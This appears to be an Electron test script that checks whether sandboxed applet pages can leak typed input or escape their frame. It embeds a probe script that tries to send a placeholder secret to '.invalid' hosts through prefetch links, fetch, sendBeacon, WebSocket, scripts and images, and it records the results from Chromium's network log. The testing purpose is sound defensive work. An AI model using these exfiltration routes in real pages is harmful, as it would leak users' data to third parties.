import { app, BrowserWindow, nativeImage, netLog, session, type WebContents } from 'electron'
import { readFileSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { runWithoutGpu } from '../electronWithoutGpu.mjs'
import { exitWithParent, keepWindowsOffScreen } from '../fullShellWindow.mjs'
import { AppletRuntimeManager } from '../../../src/main/applets/AppletRuntimeManager'
import { appletWebPictures } from '../../../src/shared/appletPictures'
import { hostAppletWebviews, inApplet } from '../appletWebviews'
import { namesIn, tryEveryWay, tryWay, WAYS } from '../pageCalls'

/**
 * A real applet page that shows pictures from the web and then tries every way out it knows to send what was "typed"
 * into it. Chromium's own network log is the witness: every name it looked up and every address it asked for. All names
 * end in `.invalid`, so nothing is ever really asked.
 */
const directory = process.env.MOUSSE_APPLET_PICTURES_DIRECTORY!
app.setPath('userData', join(directory, 'electron-user-data'))
runWithoutGpu({ app, BrowserWindow })
keepWindowsOffScreen()
exitWithParent()
app.on('window-all-closed', () => {})
setTimeout(() => app.exit(1), 40_000).unref()

/** A solid picture 8 pixels wide, by the colour of its bytes (BGRA). */
const solid = (bgra: number[]) => new Uint8Array(nativeImage.createFromBitmap(Buffer.from(Array.from({ length: 64 }, () => bgra).flat()), { width: 8, height: 8 }).toPNG())
const PICTURES: Record<string, Uint8Array> = {
  'https://pictures.invalid/html.png': solid([0, 0, 255, 255]),
  'https://pictures.invalid/css.png': solid([0, 255, 0, 255]),
  'https://pictures.invalid/script.png': solid([255, 0, 0, 255])
}
const SOURCE = {
  html: '<img id="html" src="https://pictures.invalid/html.png"><img id="gone" src="https://pictures.invalid/gone.png"><div id="css" style="width:8px;height:8px"></div>',
  css: '#css{background:url("https://pictures.invalid/css.png")}',
  js: `const photo='https://pictures.invalid/script.png';const img=new Image();img.id='script';img.crossOrigin='anonymous';img.src=photo;document.body.append(img)`
}
/** Every way a page can name an address by itself, with \`typed\` in it. Resolves with the pictures among them that drew. */
const LEAKS = `(async()=>{const typed='typed-secret';const add=(tag,set)=>{const el=document.createElement(tag);set(el);document.head.append(el);return el};
  add('link',l=>{l.rel='dns-prefetch';l.href='https://dns-'+typed+'.invalid'});add('link',l=>{l.rel='preconnect';l.href='https://preconnect-'+typed+'.invalid'});
  add('link',l=>{l.rel='prefetch';l.href='https://prefetch-'+typed+'.invalid/x'});add('link',l=>{l.rel='stylesheet';l.href='https://style-'+typed+'.invalid/x.css'});
  add('script',s=>{s.src='https://script-'+typed+'.invalid/x.js'});fetch('https://fetch-'+typed+'.invalid/x').catch(()=>{});try{navigator.sendBeacon('https://beacon-'+typed+'.invalid/x','x')}catch{}
  try{new WebSocket('wss://socket-'+typed+'.invalid/x')}catch{}
  const drew=[];const image=(src)=>new Promise(done=>{const el=new Image();el.onload=()=>{drew.push(src);done()};el.onerror=()=>done();el.src=src});
  await Promise.all([image('https://image-'+typed+'.invalid/x.png'),image('https://pictures.invalid/html.png?'+typed),image('https://pictures.invalid/'+typed+'.png'),image('http://plain-'+typed+'.invalid/x.png')]);
  return drew})()`

async function main() {
  await app.whenReady()
  app.dock?.hide()
  const log = join(directory, 'net.json')
  await netLog.startLogging(log, { captureMode: 'everything' })
  // The control: a page nothing guards, so the log is known to show what a page looks up.
  const control = new BrowserWindow({ show: false, webPreferences: { session: session.fromPartition('control') } })
  await control.loadURL('data:text/html,' + encodeURIComponent('<img src="https://control-image.invalid/x.png">'))

  const window = new BrowserWindow({ show: false, width: 1000, height: 800, transparent: true, webPreferences: { offscreen: true, contextIsolation: true, nodeIntegration: false, sandbox: true, webviewTag: true } })
  await window.loadURL('data:text/html,<body></body>')
  const errors = new Map<string, string>()
  const manager = new AppletRuntimeManager(window, (event) => { if (event.type === 'error') errors.set(event.runtimeId, String(event.payload)) }, { watchUnshown: true })
  const host = hostAppletWebviews(window, () => manager)
  const asked: string[] = []
  const read = async (address: string) => {
    asked.push(address)
    const data = PICTURES[address]
    if (!data) throw new Error('Not there.')
    return { mimeType: 'image/png', data }
  }
  const mount = (id: string, addresses = appletWebPictures(SOURCE)) =>
    host.place(id, manager.mount({ runtimeId: id, threadId: 'thread', revisionId: `rev-${id}`, source: SOURCE, pictures: { addresses, read } }), { x: 0, y: 0, width: 600, height: 400 })
  const ask = (guest: WebContents, code: string) => inApplet(guest, code) as Promise<unknown>
  /** Each img's natural width once every one has loaded or failed. */
  const WIDTHS = `Promise.all([...document.images].map(el=>el.complete?0:new Promise(done=>{el.onload=el.onerror=done}))).then(()=>Object.fromEntries([...document.images].map(el=>[el.id,el.naturalWidth])))`
  const evidence: Record<string, unknown> = {}
  try {
    const page = await mount('shows')
    evidence.widths = await ask(page, WIDTHS)
    // A picture handed over can be drawn on a canvas and read back, as a chart or an editor made of it does.
    evidence.pixel = await ask(page, `(()=>{const c=document.createElement('canvas');c.width=c.height=8;const x=c.getContext('2d');x.drawImage(document.getElementById('script'),0,0);return [...x.getImageData(4,4,1,1).data]})()`)
    const box = (await ask(page, `(()=>{const r=document.getElementById('css').getBoundingClientRect();return {x:Math.round(r.x)+3,y:Math.round(r.y)+3,width:2,height:2}})()`)) as Electron.Rectangle
    const [blue, green, red] = (await manager.capture('shows')).crop(box).toBitmap()
    evidence.css = [red, green, blue]
    evidence.leaked = await ask(page, LEAKS)
    // The page around the applet is Mousse's own and has a way out the applet lacks; the applet can't reach into it.
    evidence.around = await ask(page, `(()=>{const tries={document:()=>parent.document,script:()=>parent.RTCPeerConnection,open:()=>parent.open('https://around.invalid'),leave:()=>{top.location.href='https://around.invalid'}};return Object.fromEntries(Object.entries(tries).map(([name,reach])=>{try{reach();return [name,'reached']}catch(e){return [name,e.name]}}))})()`)
    // A link elsewhere does nothing; one within the page works.
    evidence.links = await ask(page, `(async()=>{window.stayed=1;const go=async href=>{const a=document.createElement('a');a.href=href;document.body.append(a);a.click();await new Promise(done=>setTimeout(done,200))};await go('https://leave.invalid');await go('#here');return [window.stayed,location.hash]})()`)
    // A look-up a page hints at starts a moment later: the control hints at one too, and both get the same time.
    await control.webContents.executeJavaScript(`(()=>{const l=document.createElement('link');l.rel='dns-prefetch';l.href='https://control-hint.invalid';document.head.append(l)})()`)
    await new Promise((done) => setTimeout(done, 1000))
    evidence.asked = [...asked]
    manager.unmount('shows')
    await host.remove('shows')
    // Scripts that go elsewhere: nothing is asked for, and the applet ends with a word to its card.
    const leaving = { address: "location.href='https://leave.invalid'", data: "location.href='data:text/html,gone'", blank: "location.href='about:blank'" }
    const left: Record<string, unknown> = {}
    for (const [way, code] of Object.entries(leaving)) {
      const id = `leaves-${way}`
      const guest = await mount(id, [])
      await ask(guest, code + ';0').catch(() => undefined)
      await new Promise((done) => setTimeout(done, 400))
      left[way] = errors.get(id) ?? (guest.isDestroyed() ? 'gone' : guest.mainFrame.frames[0]?.url.startsWith('mousse-applet:') ? 'stayed' : 'elsewhere')
      manager.unmount(id)
      await host.remove(id)
    }
    evidence.left = left
    // The page's own source with no pictures listed: its https: images are refused by the page itself.
    const none = await mount('none', [])
    evidence.none = await ask(none, WIDTHS)
    manager.unmount('none')
    await host.remove('none')
    const ways: Record<string, string> = {}
    for (const way of WAYS) {
      const guest = await mount(way, [])
      ways[way] = await tryWay(guest, way, { run: (code) => inApplet(guest, code) })
      manager.unmount(way)
      await host.remove(way)
    }
    evidence.ways = ways
    await tryEveryWay(control.webContents)
  } finally {
    manager.destroy()
    window.destroy()
    control.destroy()
    await netLog.stopLogging()
  }
  evidence.names = namesIn(readFileSync(log, 'utf8'))
  writeFileSync(join(directory, 'evidence.json'), JSON.stringify(evidence))
  app.exit(0)
}
main().catch((error) => { console.error(error); app.exit(1) })
